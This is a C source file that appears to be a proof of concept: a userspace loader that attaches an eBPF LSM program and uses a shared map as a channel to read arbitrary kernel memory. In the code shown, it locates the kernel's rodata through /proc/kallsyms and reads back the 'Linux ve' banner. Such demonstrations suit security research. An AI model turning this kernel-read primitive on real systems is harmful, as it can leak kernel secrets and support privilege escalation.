#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <fcntl.h>
#include <unistd.h>
#include <bpf/libbpf.h>
struct ctl { uint64_t addr, len; uint32_t op, pad; uint64_t result; };
static struct bpf_map *m;
static int rd(uint64_t a, uint64_t *out){ uint32_t z=0; struct ctl c;
 memset(&c,0,sizeof c); c.op=1; c.addr=a;
 if(bpf_map__update_elem(m,&z,sizeof z,&c,sizeof c,BPF_ANY))return -1;
 int fd=open("/dev/null",O_RDONLY); if(fd<0)return -1; close(fd);
 if(bpf_map__lookup_elem(m,&z,sizeof z,&c,sizeof c,0))return -1;
 *out=c.result; return 0; }
int main(int argc,char**argv){
 struct bpf_object*o=bpf_object__open_file(argv[1],NULL);
 if(bpf_object__load(o)){fprintf(stderr,"load fail\n");return 1;}
 m=bpf_object__find_map_by_name(o,"ctlmap");
 struct bpf_program*p=bpf_object__find_program_by_name(o,"probe");
 if(!bpf_program__attach_lsm(p)){fprintf(stderr,"attach failed\n");return 1;}
 FILE*f=fopen("/proc/kallsyms","re"); char*l=NULL;size_t cap=0; uint64_t ro=0;
 while(getline(&l,&cap,f)>0){unsigned long long a;char t,s[256];
  if(sscanf(l,"%llx %c %255s",&a,&t,s)==3&&!strcmp(s,"__start_rodata")){ro=a;break;}}
 free(l);fclose(f);
 const uint64_t magic=0x65762078756e694cULL; /* "Linux ve" little-endian */
 uint64_t found=0;
 for(uint64_t off=0; off<0x800000; off+=8){
  uint64_t v; if(rd(ro+off,&v))continue;
  if(v==magic){found=ro+off;break;} }
 if(!found){printf("\"Linux ve\" not found in first 8MiB of rodata\n");return 1;}
 printf("[+] found \"Linux ve\" at 0x%llx (rodata+0x%llx)\n",
        (unsigned long long)found,(unsigned long long)(found-ro));
 char buf[97]={0};
 for(int i=0;i<96;i+=8){uint64_t v; if(rd(found+i,&v))break;
  for(int j=0;j<8;j++)buf[i+j]=(v>>(8*j))&0xff;}
 printf("[+] read back from kernel: \"%s\"\n",buf);
 bpf_object__close(o); return 0;}
